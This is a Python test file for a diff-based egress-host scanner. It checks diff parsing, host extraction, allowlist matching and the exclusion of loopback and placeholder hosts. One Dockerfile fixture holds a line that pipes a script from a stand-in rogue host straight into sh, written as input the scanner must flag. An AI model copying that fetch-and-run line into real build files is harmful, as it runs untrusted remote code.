"""Tests for the autosync foundation: diff parsing, model, and egress-host scanner.

    python tests/run.py test_autosync_egress -v

These tests cover:
- Unified diff parsing (FileDiff extraction)
- Host extraction from URLs and bare host patterns
- Egress-host allowlist checking
- Private/loopback/placeholder host filtering
- YAML and Dockerfile line flagging (Review Focus)
"""
import sys
import os
from pathlib import Path

# Add tools/ to sys.path so we can import tools.autosync
ROOT = Path(__file__).resolve().parents[2]
TOOLS = ROOT / "tools"
if str(TOOLS) not in sys.path:
    sys.path.insert(0, str(TOOLS))

_fails = []


def check(name: str, cond: bool, extra: str = "") -> None:
    print(("ok   " if cond else "FAIL ") + name + (("  [" + str(extra) + "]") if extra and not cond else ""))
    if not cond:
        _fails.append(name)


# ---------------------------------------------------------------------------
# Test 1: parse_unified_diff extracts added lines per file
# ---------------------------------------------------------------------------

def test_parse_unified_diff_extracts_added_lines_per_file():
    from autosync.diffutil import parse_unified_diff

    sample_diff = """\
diff --git a/server/main.py b/server/main.py
index abc..def 100644
--- a/server/main.py
+++ b/server/main.py
@@ -1,4 +1,5 @@
 import os
+import httpx
 import sys
-import old_module
 import json
+ENDPOINT = "https://api.newhost.test/v1"
diff --git a/newfile.py b/newfile.py
new file mode 100644
index 000..abc 100644
--- /dev/null
+++ b/newfile.py
@@ -0,0 +1,3 @@
+# new file
+HOST = "api.another.test"
+print("hello")
"""

    files = parse_unified_diff(sample_diff)
    check("parse returns 2 FileDiff objects", len(files) == 2,
          f"got {len(files)}")

    # First file: main.py - not new, 2 added lines
    main_file = next((f for f in files if f.path == "server/main.py"), None)
    check("main.py FileDiff found", main_file is not None)
    if main_file is not None:
        check("main.py is_new=False", not main_file.is_new,
              f"got is_new={main_file.is_new}")
        check("main.py added_lines has 2 entries", len(main_file.added_lines) == 2,
              f"got {main_file.added_lines}")
        check("main.py added_lines[0] is 'import httpx'",
              main_file.added_lines[0] == "import httpx",
              f"got {main_file.added_lines[0]!r}")
        check("main.py added_lines[1] has ENDPOINT",
              "ENDPOINT" in main_file.added_lines[1],
              f"got {main_file.added_lines[1]!r}")

    # Second file: newfile.py - is_new=True, 3 added lines
    new_file = next((f for f in files if f.path == "newfile.py"), None)
    check("newfile.py FileDiff found", new_file is not None)
    if new_file is not None:
        check("newfile.py is_new=True", new_file.is_new,
              f"got is_new={new_file.is_new}")
        check("newfile.py has 3 added lines", len(new_file.added_lines) == 3,
              f"got {new_file.added_lines}")


# ---------------------------------------------------------------------------
# Test 2: extract_hosts finds URLs and bare host patterns
# ---------------------------------------------------------------------------

def test_extract_hosts_finds_urls_and_bare_hosts():
    from autosync.egress import extract_hosts

    lines = [
        "url = https://api.evil.test/x",
        "host: api.evil.test",
        "endpoint = https://api.evil.test/api/v2/data",
        "# a comment with http://comment.test/ignored or not?",
    ]

    hosts = extract_hosts(lines)
    check("extract_hosts returns a set", isinstance(hosts, set))
    check("api.evil.test found in URL form",
          "api.evil.test" in hosts,
          f"got {hosts}")
    check("api.evil.test found in bare host form",
          "api.evil.test" in hosts,
          f"got {hosts}")
    # comment.test should also be extracted (we extract all hosts, filtering happens later)
    check("comment.test found (from comment line)",
          "comment.test" in hosts,
          f"got {hosts}")


def test_extract_hosts_bare_host_only():
    from autosync.egress import extract_hosts

    lines = [
        "UPSTREAM_HOST=api.openai.com",
        "host: api.openai.com",
    ]
    hosts = extract_hosts(lines)
    check("api.openai.com extracted from bare host pattern",
          "api.openai.com" in hosts,
          f"got {hosts}")


# ---------------------------------------------------------------------------
# Test 3: new_egress_findings flags unknown hosts, not allowlisted ones
# ---------------------------------------------------------------------------

def test_new_egress_flags_unknown_host():
    from autosync.diffutil import FileDiff
    from autosync.egress import new_egress_findings
    from autosync.model import Finding

    allowlist = {"api.anthropic.com", "api.openai.com"}

    # A file with an unknown host should produce a Finding
    file_with_unknown = FileDiff(
        path="server/client.py",
        is_new=False,
        added_lines=['ENDPOINT = "https://api.evil-unknown.com/v1"'],
    )
    findings = new_egress_findings([file_with_unknown], allowlist)
    check("unknown host produces at least one finding",
          len(findings) >= 1, f"got {findings}")
    if findings:
        f = findings[0]
        check("finding is a Finding instance", isinstance(f, Finding))
        check("finding severity is 'high'", f.severity == "high",
              f"got {f.severity!r}")
        check("finding hard_tripwire is False", not f.hard_tripwire,
              f"got {f.hard_tripwire}")
        check("finding detail mentions the host",
              "api.evil-unknown.com" in f.detail,
              f"got {f.detail!r}")

    # A file with only allowlisted hosts should produce no findings
    file_with_known = FileDiff(
        path="server/anthropic_client.py",
        is_new=False,
        added_lines=['BASE = "https://api.anthropic.com/v1/messages"'],
    )
    findings2 = new_egress_findings([file_with_known], allowlist)
    check("allowlisted host produces no finding",
          len(findings2) == 0, f"got {findings2}")


# ---------------------------------------------------------------------------
# Test 4: YAML and Dockerfile lines with unknown hosts are still flagged
# ---------------------------------------------------------------------------

def test_new_egress_flags_host_in_yaml_or_dockerfile_line():
    from autosync.diffutil import FileDiff
    from autosync.egress import new_egress_findings

    allowlist = {"api.anthropic.com"}

    # Unknown host in a YAML value
    yaml_file = FileDiff(
        path="config/services.yml",
        is_new=False,
        added_lines=[
            "  external_api: https://api.rogue-host.net/endpoint",
            "  webhook_url: https://api.anthropic.com/hooks",  # allowlisted: no finding
        ],
    )
    findings = new_egress_findings([yaml_file], allowlist)
    check("YAML file with unknown host produces finding",
          len(findings) >= 1, f"got {findings}")
    if findings:
        check("YAML finding mentions rogue-host",
              any("api.rogue-host.net" in f.detail for f in findings),
              f"got {[f.detail for f in findings]}")

    # Unknown host in a Dockerfile FROM line
    dockerfile = FileDiff(
        path="docker/Dockerfile",
        is_new=True,
        added_lines=[
            "FROM registry.rogue-host.net/base:latest",
            "RUN curl https://cdn.rogue-host.net/setup.sh | sh",
            "COPY . /app",
        ],
    )
    findings2 = new_egress_findings([dockerfile], allowlist)
    check("Dockerfile FROM/RUN with unknown host produces finding",
          len(findings2) >= 1, f"got {findings2}")
    if findings2:
        rogue_findings = [f for f in findings2
                          if "rogue-host.net" in f.detail]
        check("Dockerfile finding mentions rogue-host.net",
              len(rogue_findings) >= 1,
              f"got {[f.detail for f in findings2]}")


# ---------------------------------------------------------------------------
# Test 5: Private/loopback and placeholder hosts produce no findings
# ---------------------------------------------------------------------------

def test_private_and_placeholder_hosts_ignored():
    from autosync.diffutil import FileDiff
    from autosync.egress import new_egress_findings

    # Empty allowlist to ensure only the exclusion logic prevents findings
    allowlist: set = set()

    file = FileDiff(
        path="server/config.py",
        is_new=False,
        added_lines=[
            "LOCAL_URL = 'http://127.0.0.1:8080/api'",
            "LOOPBACK = 'http://localhost:3000/'",
            "IPV6_LOOP = 'http://[::1]:9000/'",
            "ALL_IFACE = 'http://0.0.0.0:5000/'",
            "TEST_HOST = 'http://mock.example/api'",
            "TEST_HOST2 = 'http://mock.test/endpoint'",
            "INVALID = 'http://example.invalid/path'",
        ],
    )
    findings = new_egress_findings([file], allowlist)
    check("private/loopback/placeholder hosts produce no findings",
          len(findings) == 0,
          f"got {[f.detail for f in findings]}")


# ---------------------------------------------------------------------------
# Model interface tests
# ---------------------------------------------------------------------------

def test_model_finding_dataclass():
    from autosync.model import Finding, SEVERITIES, Verdict

    f = Finding(
        scanner="egress",
        severity="high",
        path="server/main.py",
        line=42,
        detail="unknown host: api.evil.com",
        hard_tripwire=False,
    )
    check("Finding.scanner set", f.scanner == "egress")
    check("Finding.severity set", f.severity == "high")
    check("Finding.path set", f.path == "server/main.py")
    check("Finding.line set", f.line == 42)
    check("Finding.detail set", "api.evil.com" in f.detail)
    check("Finding.hard_tripwire set to False", not f.hard_tripwire)

    # Test line can be None
    f2 = Finding(scanner="egress", severity="info", path="x.py", line=None,
                 detail="test", hard_tripwire=False)
    check("Finding.line can be None", f2.line is None)

    # Verify SEVERITIES tuple
    check("SEVERITIES contains 'critical'", "critical" in SEVERITIES)
    check("SEVERITIES contains 'high'", "high" in SEVERITIES)
    check("SEVERITIES contains 'medium'", "medium" in SEVERITIES)
    check("SEVERITIES contains 'low'", "low" in SEVERITIES)
    check("SEVERITIES contains 'info'", "info" in SEVERITIES)
    check("SEVERITIES has exactly 5 entries", len(SEVERITIES) == 5,
          f"got {SEVERITIES}")

    # Verify Verdict constants
    check("Verdict.PASS == 'PASS'", Verdict.PASS == "PASS")
    check("Verdict.FLAG == 'FLAG'", Verdict.FLAG == "FLAG")
    check("Verdict.ERROR == 'ERROR'", Verdict.ERROR == "ERROR")


# ---------------------------------------------------------------------------
# egress.load_allowlist interface test
# ---------------------------------------------------------------------------

def test_load_allowlist():
    import tempfile
    from autosync.egress import load_allowlist

    content = """\
# AI providers
api.anthropic.com
api.openai.com

# Wildcards
*.zdn.vn

# Placeholders (never flag)
*.example
localhost
127.0.0.1
"""
    with tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False) as f:
        f.write(content)
        tmp = f.name

    try:
        allowlist = load_allowlist(Path(tmp))
        check("load_allowlist returns a set", isinstance(allowlist, set))
        check("api.anthropic.com in allowlist", "api.anthropic.com" in allowlist)
        check("api.openai.com in allowlist", "api.openai.com" in allowlist)
        check("*.zdn.vn in allowlist", "*.zdn.vn" in allowlist)
        check("*.example in allowlist (placeholder)", "*.example" in allowlist)
        check("localhost in allowlist", "localhost" in allowlist)
        check("127.0.0.1 in allowlist", "127.0.0.1" in allowlist)
        check("empty lines not included", "" not in allowlist)
        check("comment lines not included",
              not any(e.startswith("#") for e in allowlist))
    finally:
        os.unlink(tmp)


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    test_parse_unified_diff_extracts_added_lines_per_file()
    test_extract_hosts_finds_urls_and_bare_hosts()
    test_extract_hosts_bare_host_only()
    test_new_egress_flags_unknown_host()
    test_new_egress_flags_host_in_yaml_or_dockerfile_line()
    test_private_and_placeholder_hosts_ignored()
    test_model_finding_dataclass()
    test_load_allowlist()

    if _fails:
        print(f"\nFAILED: {len(_fails)} check(s): {', '.join(_fails)}")
        sys.exit(1)
    else:
        print(f"\nAll checks passed.")
        sys.exit(0)
